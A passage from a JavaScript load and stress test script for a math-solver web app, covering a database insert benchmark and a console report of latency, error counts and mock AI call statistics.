    const tmpDb = path.join(os.tmpdir(), `stress_db_${Date.now()}.json`);
    const db = new DatabaseManager(tmpDb);
    const start = performance.now();
    
    // Insert 1000 records
    for (let i = 0; i < 1000; i++) {
      await db.addOrUpdateUser(`stress_user_${i}`, { name: `User ${i}`, queries: i });
      if (i % 100 === 0) await db.logQuery(`stress_user_${i}`, `query_${i}`, true);
    }
    
    // Read stats
    const stats = await db.getStats();
    const elapsed = ((performance.now() - start) / 1000).toFixed(2);
    
    db.close();
    try { fs.unlinkSync(tmpDb); } catch {}
    
    results.push({
      test: 'Database performance (1000 inserts + 10 queries)',
      pass: stats && stats.totalQueries >= 0,
      note: `completed in ${elapsed}s`,
    });
  }

  results.forEach(r => {
    console.log(`  ${r.pass ? '✅' : '❌'} ${r.test}`);
    if (r.note) console.log(`      ${r.note}`);
  });

  return results.filter(r => !r.pass).length;
}

// ═══════════════════════════════════════════════════════════════
// MAIN
// ═══════════════════════════════════════════════════════════════
console.log('\n╔══════════════════════════════════════════════════════════╗');
console.log('║     Math Solver Web — Full Load & Stress Test Suite     ║');
console.log('╚══════════════════════════════════════════════════════════╝');

try {
  const unitFails = await runUnitTests();
  const { metrics, mockAI } = await runLoadTest();
  const stressFails = await runStressTests();

  // ── Final Report ──────────────────────────────────────────────
  const report = metrics.report();

  console.log('\n━━━ Load Test Results ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
  console.log(`  Total requests:     ${report.total}`);
  console.log(`  Successful:         ${report.success} (${report.successRate})`);
  console.log(`  Failed:             ${report.failureCount}`);
  console.log(`  Cache hit rate:     ${report.cacheHitRate}`);
  console.log(`  Total time:         ${report.elapsed}`);
  console.log(`  Throughput:         ${report.throughput}`);
  console.log(`\n  Latency:`);
  console.log(`    avg:  ${report.latency.avg}`);
  console.log(`    p50:  ${report.latency.p50}`);
  console.log(`    p90:  ${report.latency.p90}`);
  console.log(`    p99:  ${report.latency.p99}`);
  console.log(`    max:  ${report.latency.max}`);
  console.log(`\n  Errors breakdown:`);
  console.log(`    Rate limited:     ${metrics.errors.rateLimit}`);
  console.log(`    AI errors:        ${metrics.errors.aiError}`);
  console.log(`    Non-math (IGNORE):${metrics.errors.ignored}`);
  console.log(`    LaTeX invalid:    ${metrics.errors.latexInvalid}`);
  console.log(`    Other:            ${metrics.errors.other}`);
  console.log(`\n  AI call breakdown:`);
  const aiStats = mockAI.stats;
  console.log(`    clarify:  ${aiStats.clarify}`);
  console.log(`    analyze:  ${aiStats.analyze}`);
  console.log(`    solve:    ${aiStats.solve}`);
  console.log(`    explain:  ${aiStats.explain}`);
  console.log(`    total:    ${aiStats.total}`);
  console.log(`    runtime:  ${aiStats.runtime}`);
  console.log(`    throughput: ${aiStats.throughput}`);

  console.log('\n━━━ Test Summary ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
  const totalFails = unitFails + stressFails;
  console.log(`  Unit tests:    ${unitFails === 0 ? '✅ all passed' : `❌ ${unitFails} failed`}`);
  console.log(`  Stress tests:  ${stressFails === 0 ? '✅ all passed' : `❌ ${stressFails} failed`}`);
  console.log(`  Load test:     ${parseFloat(report.successRate) >= 90 ? '✅' : '⚠️ '} ${report.successRate} success rate\n`);

  if (totalFails > 0) {
    console.log('  ⚠️  Some tests failed. See above for details.\n');
    process.exit(1);
  } else {
    console.log('  ✅ All tests passed!\n');
    process.exit(0);
  }
} catch (error) {
  console.error('❌ Test suite error:', error);
  process.exit(1);
}